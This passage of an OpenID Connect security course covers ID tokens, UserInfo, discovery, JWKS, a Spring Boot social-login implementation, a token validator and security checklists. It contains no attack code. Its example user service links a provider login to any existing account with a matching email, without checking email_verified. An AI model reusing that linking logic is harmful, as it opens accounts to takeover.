│  • Requires access token with appropriate scopes                        │
│  • Claims returned depend on scopes in access token                     │
│  • sub claim MUST match sub in ID token                                 │
│                                                                         │
│                                                                         │
│  ID TOKEN vs USERINFO:                                                  │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │                                                                 │   │
│  │  ID TOKEN:                                                      │   │
│  │  • For authentication (who is this?)                            │   │
│  │  • Signed by IdP (tamper-proof)                                 │   │
│  │  • Validated once at login                                      │   │
│  │  • Claims from authentication time                              │   │
│  │                                                                 │   │
│  │  USERINFO:                                                      │   │
│  │  • For getting user attributes                                  │   │
│  │  • Fresh data (real-time)                                       │   │
│  │  • Can be called multiple times                                 │   │
│  │  • Requires valid access token                                  │   │
│  │                                                                 │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 6. OIDC DISCOVERY

### Discovery Document

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      OIDC DISCOVERY                                     │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Discovery = Automatic configuration via well-known endpoint            │
│                                                                         │
│  URL: https://{issuer}/.well-known/openid-configuration                 │
│                                                                         │
│  EXAMPLES:                                                              │
│  • Google: https://accounts.google.com/.well-known/openid-configuration │
│  • Microsoft: https://login.microsoftonline.com/{tenant}/v2.0/          │
│               .well-known/openid-configuration                          │
│  • Okta: https://{domain}.okta.com/.well-known/openid-configuration     │
│                                                                         │
│                                                                         │
│  RESPONSE EXAMPLE (Google):                                             │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │  {                                                              │    │
│  │    "issuer": "https://accounts.google.com",                     │    │
│  │                                                                 │    │
│  │    // Endpoints                                                 │    │
│  │    "authorization_endpoint":                                    │    │
│  │      "https://accounts.google.com/o/oauth2/v2/auth",            │    │
│  │    "token_endpoint":                                            │    │
│  │      "https://oauth2.googleapis.com/token",                     │    │
│  │    "userinfo_endpoint":                                         │    │
│  │      "https://openidconnect.googleapis.com/v1/userinfo",        │    │
│  │    "revocation_endpoint":                                       │    │
│  │      "https://oauth2.googleapis.com/revoke",                    │    │
│  │    "jwks_uri":                                                  │    │
│  │      "https://www.googleapis.com/oauth2/v3/certs",              │    │
│  │                                                                 │    │
│  │    // Supported features                                        │    │
│  │    "response_types_supported": [                                │    │
│  │      "code", "token", "id_token",                               │    │
│  │      "code token", "code id_token", ...                         │    │
│  │    ],                                                           │    │
│  │    "subject_types_supported": ["public"],                       │    │
│  │    "id_token_signing_alg_values_supported": ["RS256"],          │    │
│  │    "scopes_supported": [                                        │    │
│  │      "openid", "email", "profile", ...                          │    │
│  │    ],                                                           │    │
│  │    "claims_supported": [                                        │    │
│  │      "sub", "email", "email_verified",                          │    │
│  │      "name", "picture", ...                                     │    │
│  │    ],                                                           │    │
│  │    "code_challenge_methods_supported": ["plain", "S256"]        │    │
│  │  }                                                              │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│                                                                         │
│  WHY DISCOVERY IS IMPORTANT:                                            │
│  • No need to hardcode endpoints                                        │
│  • Automatic endpoint updates                                           │
│  • Know what features provider supports                                 │
│  • Get JWKS URI for signature validation                                │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### JWKS (JSON Web Key Set)

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      JWKS ENDPOINT                                      │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  JWKS = Public keys for verifying token signatures                      │
│                                                                         │
│  URL: From discovery document's "jwks_uri" field                        │
│                                                                         │
│  RESPONSE:                                                              │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │  {                                                              │    │
│  │    "keys": [                                                    │    │
│  │      {                                                          │    │
│  │        "kty": "RSA",              // Key type                   │    │
│  │        "alg": "RS256",            // Algorithm                  │    │
│  │        "use": "sig",              // Usage (signature)          │    │
│  │        "kid": "12345",            // Key ID (matches JWT header)│    │
│  │        "n": "0vx7agoebG...",      // RSA modulus (base64url)    │    │
│  │        "e": "AQAB"                // RSA exponent               │    │
│  │      },                                                         │    │
│  │      {                                                          │    │
│  │        "kty": "RSA",                                            │    │
│  │        "alg": "RS256",                                          │    │
│  │        "use": "sig",                                            │    │
│  │        "kid": "67890",            // Different key              │    │
│  │        "n": "w0vL3axx...",                                      │    │
│  │        "e": "AQAB"                                              │    │
│  │      }                                                          │    │
│  │    ]                                                            │    │
│  │  }                                                              │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│                                                                         │
│  HOW TOKEN VALIDATION WORKS:                                            │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  1. Receive ID token with header: {"kid": "12345", ...}         │    │
│  │  2. Fetch JWKS from jwks_uri                                    │    │
│  │  3. Find key with matching kid: "12345"                         │    │
│  │  4. Use that public key to verify signature                     │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│                                                                         │
│  WHY MULTIPLE KEYS?                                                     │
│  • Key rotation - old tokens still valid during rotation                │
│  • Different keys for different purposes                                │
│  • Gradual key deprecation                                              │
│                                                                         │
│                                                                         │
│  CACHING:                                                               │
│  • Cache JWKS (don't fetch on every request!)                           │
│  • Refresh when: unknown kid, periodically, or on cache-control         │
│  • Typical cache time: 1-24 hours                                       │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 7. IMPLEMENTING "LOGIN WITH GOOGLE" IN SPRING BOOT

### Complete Implementation

java

```java
// application.yml
spring:
  security:
    oauth2:
      client:
        registration:
          google:
            client-id: ${GOOGLE_CLIENT_ID}
            client-secret: ${GOOGLE_CLIENT_SECRET}
            scope:
              - openid
              - email
              - profile
            redirect-uri: "{baseUrl}/login/oauth2/code/{registrationId}"
          
          github:
            client-id: ${GITHUB_CLIENT_ID}
            client-secret: ${GITHUB_CLIENT_SECRET}
            scope:
              - user:email
              - read:user
        
        provider:
          # Google config auto-discovered from:
          # https://accounts.google.com/.well-known/openid-configuration
          
          github:
            # GitHub doesn't fully support OIDC, need manual config
            authorization-uri: https://github.com/login/oauth/authorize
            token-uri: https://github.com/login/oauth/access_token
            user-info-uri: https://api.github.com/user
            user-name-attribute: login

// Security Configuration
@Configuration
@EnableWebSecurity
public class SecurityConfig {
    
    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/", "/login", "/error", "/css/**", "/js/**").permitAll()
                .anyRequest().authenticated()
            )
            .oauth2Login(oauth2 -> oauth2
                .loginPage("/login")
                .defaultSuccessUrl("/dashboard")
                .failureUrl("/login?error")
                .userInfoEndpoint(userInfo -> userInfo
                    .oidcUserService(oidcUserService())
                    .userService(oauth2UserService())
                )
            )
            .logout(logout -> logout
                .logoutSuccessUrl("/")
                .invalidateHttpSession(true)
                .clearAuthentication(true)
            );
        
        return http.build();
    }
    
    // For OIDC providers (Google, Microsoft, etc.)
    @Bean
    public OidcUserService oidcUserService() {
        OidcUserService delegate = new OidcUserService();
        
        return userRequest -> {
            // Load user from IdP
            OidcUser oidcUser = delegate.loadUser(userRequest);
            
            // Extract claims
            String email = oidcUser.getEmail();
            String name = oidcUser.getFullName();
            String sub = oidcUser.getSubject();
            String issuer = oidcUser.getIssuer().toString();
            
            // Create or update user in your database
            User user = userService.findOrCreateFromOidc(
                issuer,
                sub,
                email,
                name,
                oidcUser.getPicture()
            );
            
            // Return custom principal with your user entity
            return new CustomOidcUser(oidcUser, user);
        };
    }
    
    // For non-OIDC OAuth2 providers (GitHub, etc.)
    @Bean
    public OAuth2UserService<OAuth2UserRequest, OAuth2User> oauth2UserService() {
        DefaultOAuth2UserService delegate = new DefaultOAuth2UserService();
        
        return userRequest -> {
            OAuth2User oauth2User = delegate.loadUser(userRequest);
            
            String registrationId = userRequest.getClientRegistration().getRegistrationId();
            
            // Extract user info based on provider
            String email, name, externalId;
            
            if ("github".equals(registrationId)) {
                externalId = oauth2User.getAttribute("id").toString();
                email = oauth2User.getAttribute("email");
                name = oauth2User.getAttribute("name");
                
                // GitHub might not return email, need to fetch separately
                if (email == null) {
                    email = fetchGitHubEmail(userRequest.getAccessToken().getTokenValue());
                }
            } else {
                throw new OAuth2AuthenticationException("Unknown provider: " + registrationId);
            }
            
            // Create or update user
            User user = userService.findOrCreateFromOAuth(
                registrationId,
                externalId,
                email,
                name
            );
            
            return new CustomOAuth2User(oauth2User, user);
        };
    }
    
    private String fetchGitHubEmail(String accessToken) {
        // GitHub requires separate API call for email
        RestTemplate restTemplate = new RestTemplate();
        HttpHeaders headers = new HttpHeaders();
        headers.setBearerAuth(accessToken);
        
        ResponseEntity<List> response = restTemplate.exchange(
            "https://api.github.com/user/emails",
            HttpMethod.GET,
            new HttpEntity<>(headers),
            List.class
        );
        
        List<Map<String, Object>> emails = response.getBody();
        return emails.stream()
            .filter(e -> Boolean.TRUE.equals(e.get("primary")))
            .map(e -> (String) e.get("email"))
            .findFirst()
            .orElse(null);
    }
}

// Custom User Principal
public class CustomOidcUser implements OidcUser {
    
    private final OidcUser delegate;
    private final User appUser;  // Your application's User entity
    
    public CustomOidcUser(OidcUser delegate, User appUser) {
        this.delegate = delegate;
        this.appUser = appUser;
    }
    
    // Delegate OidcUser methods
    @Override
    public OidcIdToken getIdToken() { return delegate.getIdToken(); }
    
    @Override
    public OidcUserInfo getUserInfo() { return delegate.getUserInfo(); }
    
    @Override
    public Map<String, Object> getClaims() { return delegate.getClaims(); }
    
    @Override
    public Map<String, Object> getAttributes() { return delegate.getAttributes(); }
    
    @Override
    public Collection<? extends GrantedAuthority> getAuthorities() {
        // Combine OIDC authorities with app-specific roles
        Set<GrantedAuthority> authorities = new HashSet<>(delegate.getAuthorities());
        appUser.getRoles().forEach(role -> 
            authorities.add(new SimpleGrantedAuthority("ROLE_" + role)));
        return authorities;
    }
    
    @Override
    public String getName() { return appUser.getId().toString(); }
    
    // App-specific methods
    public User getAppUser() { return appUser; }
    public Long getUserId() { return appUser.getId(); }
}

// User Service
@Service
@Transactional
public class UserService {
    
    private final UserRepository userRepository;
    private final ExternalIdentityRepository externalIdentityRepository;
    
    /**
     * Find existing user or create new one from OIDC claims
     */
    public User findOrCreateFromOidc(String issuer, String subject, 
                                     String email, String name, String picture) {
        // Look up by external identity (issuer + subject)
        return externalIdentityRepository
            .findByIssuerAndSubject(issuer, subject)
            .map(ExternalIdentity::getUser)
            .orElseGet(() -> {
                // Check if user exists by email
                User user = userRepository.findByEmail(email)
                    .orElseGet(() -> createUser(email, name, picture));
                
                // Link external identity
                ExternalIdentity identity = new ExternalIdentity();
                identity.setIssuer(issuer);
                identity.setSubject(subject);
                identity.setUser(user);
                externalIdentityRepository.save(identity);
                
                return user;
            });
    }
    
    private User createUser(String email, String name, String picture) {
        User user = new User();
        user.setEmail(email);
        user.setName(name);
        user.setPicture(picture);
        user.setRoles(Set.of("USER"));
        user.setCreatedAt(Instant.now());
        return userRepository.save(user);
    }
}

// Entity for tracking external identities
@Entity
@Table(name = "external_identities", 
       uniqueConstraints = @UniqueConstraint(columnNames = {"issuer", "subject"}))
public class ExternalIdentity {
    
    @Id
    @GeneratedValue(strategy = GenerationType.IDENTITY)
    private Long id;
    
    @Column(nullable = false)
    private String issuer;  // e.g., "https://accounts.google.com"
    
    @Column(nullable = false)
    private String subject; // e.g., "10987654321"
    
    @ManyToOne(fetch = FetchType.LAZY)
    @JoinColumn(name = "user_id", nullable = false)
    private User user;
    
    private Instant linkedAt;
    
    // Getters and setters...
}

// Login Page Controller
@Controller
public class LoginController {
    
    @GetMapping("/login")
    public String loginPage() {
        return "login";
    }
    
    @GetMapping("/dashboard")
    public String dashboard(@AuthenticationPrincipal CustomOidcUser principal, Model model) {
        model.addAttribute("user", principal.getAppUser());
        return "dashboard";
    }
}
```

### Login Page Template (Thymeleaf)

html

```html
<!DOCTYPE html>
<html xmlns:th="http://www.thymeleaf.org">
<head>
    <title>Login</title>
    <style>
        .login-container { max-width: 400px; margin: 100px auto; padding: 20px; }
        .social-login { margin: 20px 0; }
        .social-btn { 
            display: block; width: 100%; padding: 12px; margin: 10px 0;
            border: none; border-radius: 4px; cursor: pointer; font-size: 16px;
        }
        .google-btn { background: #4285f4; color: white; }
        .github-btn { background: #333; color: white; }
        .microsoft-btn { background: #00a4ef; color: white; }
    </style>
</head>
<body>
    <div class="login-container">
        <h1>Welcome</h1>
        
        <div th:if="${param.error}" class="error">
            Login failed. Please try again.
        </div>
        
        <div class="social-login">
            <h3>Sign in with:</h3>
            
            <a href="/oauth2/authorization/google">
                <button class="social-btn google-btn">
                    🔵 Continue with Google
                </button>
            </a>
            
            <a href="/oauth2/authorization/github">
                <button class="social-btn github-btn">
                    ⚫ Continue with GitHub
                </button>
            </a>
            
            <a href="/oauth2/authorization/microsoft">
                <button class="social-btn microsoft-btn">
                    🔷 Continue with Microsoft
                </button>
            </a>
        </div>
    </div>
</body>
</html>
```

---

## 8. ID TOKEN VALIDATION

### Complete Validation Checklist


```java
@Service
public class IdTokenValidator {
    
    private final JwkSetCache jwkSetCache;
    private final String expectedIssuer;
    private final String expectedClientId;
    
    /**
     * Validates an ID token completely
     */
    public OidcIdToken validate(String idTokenString, String expectedNonce) {
        try {
            // 1. Parse the JWT
            SignedJWT signedJwt = SignedJWT.parse(idTokenString);
            JWTClaimsSet claims = signedJwt.getJWTClaimsSet();
            
            // 2. Validate issuer (iss)
            String issuer = claims.getIssuer();
            if (!expectedIssuer.equals(issuer)) {
                throw new InvalidTokenException("Invalid issuer: " + issuer);
            }
            
            // 3. Validate audience (aud)
            List<String> audience = claims.getAudience();
            if (!audience.contains(expectedClientId)) {
                throw new InvalidTokenException("Token not intended for this client");
            }
            
            // 4. If multiple audiences, check azp
            if (audience.size() > 1) {
                String azp = claims.getStringClaim("azp");
                if (!expectedClientId.equals(azp)) {
                    throw new InvalidTokenException("Invalid authorized party");
                }
            }
            
            // 5. Validate expiration (exp)
            Date expiration = claims.getExpirationTime();
            if (expiration == null || expiration.before(new Date())) {
                throw new InvalidTokenException("Token expired");
            }
            
            // 6. Validate issued at (iat)
            Date issuedAt = claims.getIssueTime();
            if (issuedAt == null) {
                throw new InvalidTokenException("Missing iat claim");
            }
            // Optional: reject tokens issued too long ago
            long maxAge = Duration.ofHours(24).toMillis();
            if (issuedAt.getTime() < System.currentTimeMillis() - maxAge) {
                throw new InvalidTokenException("Token too old");
            }
            
            // 7. Validate nonce (if provided)
            String nonce = claims.getStringClaim("nonce");
            if (expectedNonce != null) {
                if (!expectedNonce.equals(nonce)) {
                    throw new InvalidTokenException("Nonce mismatch - possible replay attack");
                }
            }
            
            // 8. Verify signature
            if (!verifySignature(signedJwt)) {
                throw new InvalidTokenException("Invalid signature");
            }
            
            // 9. Build OidcIdToken
            return OidcIdToken.withTokenValue(idTokenString)
                .issuedAt(issuedAt.toInstant())
                .expiresAt(expiration.toInstant())
                .claims(c -> c.putAll(claims.getClaims()))
                .build();
                
        } catch (ParseException e) {
            throw new InvalidTokenException("Failed to parse ID token", e);
        }
    }
    
    private boolean verifySignature(SignedJWT signedJwt) {
        try {
            // Get key ID from header
            String kid = signedJwt.getHeader().getKeyID();
            
            // Fetch public key from JWKS
            JWK jwk = jwkSetCache.getKey(expectedIssuer, kid);
            if (jwk == null) {
                throw new InvalidTokenException("Unknown key: " + kid);
            }
            
            // Verify signature
            RSAKey rsaKey = jwk.toRSAKey();
            JWSVerifier verifier = new RSASSAVerifier(rsaKey.toRSAPublicKey());
            
            return signedJwt.verify(verifier);
            
        } catch (Exception e) {
            throw new InvalidTokenException("Signature verification failed", e);
        }
    }
}

// JWKS Cache
@Component
public class JwkSetCache {
    
    private final Map<String, CachedJwkSet> cache = new ConcurrentHashMap<>();
    private final Duration cacheDuration = Duration.ofHours(1);
    
    public JWK getKey(String issuer, String keyId) {
        CachedJwkSet cached = cache.get(issuer);
        
        // Refresh if expired or key not found
        if (cached == null || cached.isExpired() || cached.getKey(keyId) == null) {
            cached = refresh(issuer);
        }
        
        return cached.getKey(keyId);
    }
    
    private CachedJwkSet refresh(String issuer) {
        try {
            // Fetch discovery document
            String discoveryUrl = issuer + "/.well-known/openid-configuration";
            RestTemplate restTemplate = new RestTemplate();
            Map<String, Object> config = restTemplate.getForObject(discoveryUrl, Map.class);
            
            // Fetch JWKS
            String jwksUri = (String) config.get("jwks_uri");
            String jwksJson = restTemplate.getForObject(jwksUri, String.class);
            JWKSet jwkSet = JWKSet.parse(jwksJson);
            
            CachedJwkSet cached = new CachedJwkSet(jwkSet, Instant.now().plus(cacheDuration));
            cache.put(issuer, cached);
            
            return cached;
            
        } catch (Exception e) {
            throw new RuntimeException("Failed to fetch JWKS", e);
        }
    }
    
    @Data
    @AllArgsConstructor
    private static class CachedJwkSet {
        private JWKSet jwkSet;
        private Instant expiresAt;
        
        boolean isExpired() {
            return Instant.now().isAfter(expiresAt);
        }
        
        JWK getKey(String keyId) {
            return jwkSet.getKeyByKeyId(keyId);
        }
    }
}
```

---

## 9. OIDC SECURITY BEST PRACTICES
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      OIDC SECURITY CHECKLIST                            │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  ID TOKEN VALIDATION:                                                   │
│  □ Verify signature using provider's public key (JWKS)                  │
│  □ Validate issuer (iss) matches expected provider                      │
│  □ Validate audience (aud) contains your client_id                      │
│  □ Check expiration (exp) - reject expired tokens                       │
│  □ Validate nonce matches your session (replay protection)              │
│  □ Check azp if multiple audiences                                      │
│                                                                         │
│  USER IDENTITY:                                                         │
│  □ Use sub claim as primary identifier (not email!)                     │
│  □ Combine issuer + sub for globally unique ID                          │
│  □ Store external identities separately from user records               │
│  □ Allow users to link multiple providers                               │
│                                                                         │
│  TOKEN HANDLING:                                                        │
│  □ ID token is for YOUR app only - never send to APIs                   │
│  □ Use access token for API calls                                       │
│  □ Don't store sensitive claims from ID token unnecessarily             │
│  □ Clear tokens on logout                                               │
│                                                                         │
│  SESSION MANAGEMENT:                                                    │
│  □ Use state parameter (CSRF protection)                                │
│  □ Use nonce parameter (replay protection)                              │
│  □ Implement proper session timeout                                     │
│  □ Support logout (local and IdP)                                       │
│                                                                         │
│  CONFIGURATION:                                                         │
│  □ Use discovery endpoint when available                                │
│  □ Cache JWKS with appropriate refresh                                  │
│  □ Keep client_secret secure                                            │
│  □ Use PKCE for public clients                                          │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## ✅ SECURITY CHECKLIST FOR SESSION 13
```
□ Always include scope=openid for OIDC (not just OAuth)
□ Validate ALL required ID token claims
□ Use nonce parameter for replay protection
□ Verify signature using JWKS
□ Use sub (not email) as user identifier
□ Store issuer + sub for unique user identification
□ ID token for authentication, access token for APIs
□ Cache JWKS appropriately
□ Use discovery endpoint for configuration
□ Support multiple identity providers
```

---

## 🚫 COMMON MISTAKES
```
1. "We use email as the user ID"
   → Email can change, same email at different providers
   → Use sub claim (stable, unique per provider)

2. "We send the ID token to our API"
   → ID token is for YOUR app, not APIs
   → Send access token to APIs

3. "We skip nonce because we use PKCE"
   → PKCE protects code exchange
   → Nonce protects ID token replay
   → Use both!

4. "We trust ID token claims without validation"
   → Always validate signature, iss, aud, exp
   → ID token could be forged or replayed

5. "We fetch JWKS on every request"
   → Very slow! Cache JWKS
   → Refresh periodically or on unknown kid

6. "GitHub uses OIDC like Google"
   → GitHub is OAuth 2.0 only (mostly)
   → No ID token, need UserInfo API
   → Handle each provider's specifics
```

---

# SESSION 14: LDAP & DIRECTORY SERVICES Enterprise Identity Management - Active Directory & LDAP